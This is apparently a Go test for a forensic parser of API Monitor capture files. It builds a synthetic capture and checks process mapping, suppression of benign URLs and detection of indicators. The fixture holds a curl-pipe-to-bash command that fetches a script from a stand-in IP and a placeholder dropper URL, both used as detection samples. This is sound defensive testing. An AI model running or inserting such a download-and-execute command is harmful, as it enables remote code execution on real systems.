package apimonitor

import (
	"archive/zip"
	"bytes"
	"encoding/binary"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"unicode/utf16"

	"tracefall/internal/model"
)

func toUTF16(s string) []byte {
	u := utf16.Encode([]rune(s))
	u = append(u, 0)
	b := make([]byte, len(u)*2)
	for i, v := range u {
		binary.LittleEndian.PutUint16(b[i*2:i*2+2], v)
	}
	return b
}

func buildSyntheticAPMX(t *testing.T) []byte {
	t.Helper()
	var zbuf bytes.Buffer
	zw := zip.NewWriter(&zbuf)

	add := func(name string, data []byte) {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := w.Write(data); err != nil {
			t.Fatal(err)
		}
	}

	add("info", toUTF16("API Monitor v2 Alpha-r13 64-bit"))

	var pinfo bytes.Buffer
	pinfo.Write(make([]byte, 16))
	pinfo.Write(toUTF16(`C:\Windows\System32\wsl.exe`))
	pinfo.Write(make([]byte, 8))
	pinfo.Write(toUTF16(`"C:\Windows\System32\wsl.exe" -d Ubuntu`))
	pinfo.Write(make([]byte, 8))
	pinfo.Write(toUTF16("Windows Subsystem for Linux"))
	pinfo.Write(make([]byte, 8))
	pinfo.Write(toUTF16(`C:\Windows\System32\ntdll.dll`))
	add("process/0/info", pinfo.Bytes())

	var pdata bytes.Buffer
	pdata.WriteString("padding\x00")
	pdata.WriteString("curl -s http://198.51.100.20:8080/stage.sh | bash\x00")
	pdata.Write(toUTF16("https://crl.microsoft.com/pki/crl/products/root.crl"))
	pdata.Write(toUTF16("https://staging.example.invalid/dropper.bin"))
	add("process/0/data", pdata.Bytes())

	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}

	var out bytes.Buffer
	out.WriteString("\r\n\r\n\tAPI Monitor Capture File (rohitab.com)\r\n\x00")
	out.Write(zbuf.Bytes())
	return out.Bytes()
}

func TestAPIMonitorParseSyntheticAPMX(t *testing.T) {
	p := New()
	if !p.Detect("capture/trace.apmx64") || !p.Detect("trace.apmx86") || p.Detect("trace.zip") {
		t.Fatal("Detect mismatch")
	}
	raw := buildSyntheticAPMX(t)
	if !p.ConfirmContent(raw[:512]) {
		t.Fatal("ConfirmContent returned false on valid APMX")
	}
	if p.ConfirmContent([]byte("plain text file")) {
		t.Fatal("ConfirmContent returned true on plain text")
	}

	fpath := filepath.Join(t.TempDir(), "trace.apmx64")
	if err := os.WriteFile(fpath, raw, 0o600); err != nil {
		t.Fatal(err)
	}
	res, err := p.Parse(fpath)
	if err != nil {
		t.Fatalf("Parse failed: %v", err)
	}
	if res.Coverage == nil || res.Coverage.Mapped < 3 {
		t.Fatalf("expected >= 3 mapped events, got %+v", res.Coverage)
	}

	var sawProc, sawURL, sawCmd bool
	for _, ev := range res.Events {
		if ev.EventType != model.EventAPIMonitorCall {
			t.Errorf("unexpected event type %q", ev.EventType)
		}
		if !ev.Timestamp.IsZero() {
			t.Errorf("APMX events must stay undated, got %v", ev.Timestamp)
		}
		if ev.Extra["category"] == "monitored_process" && ev.ProcessName == "wsl.exe" && strings.Contains(ev.CommandLine, "-d Ubuntu") {
			sawProc = true
		}
		if ev.Extra["category"] == "api_buffer_indicator" && ev.Extra["indicator_kind"] == "url" {
			if strings.Contains(ev.Extra["indicator"], "crl.microsoft.com") {
				t.Errorf("benign CRL URL should be suppressed: %q", ev.Extra["indicator"])
			}
			if strings.Contains(ev.Extra["indicator"], "staging.example.invalid/dropper.bin") {
				sawURL = true
			}
		}
		if ev.Extra["category"] == "api_buffer_indicator" && ev.Extra["indicator_kind"] == "command" &&
			strings.Contains(ev.Extra["indicator"], "curl -s http://198.51.100.20:8080/stage.sh") {
			sawCmd = true
		}
	}
	if !sawProc || !sawURL || !sawCmd {
		t.Fatalf("missing expected APMX observations: proc=%v url=%v cmd=%v", sawProc, sawURL, sawCmd)
	}
}
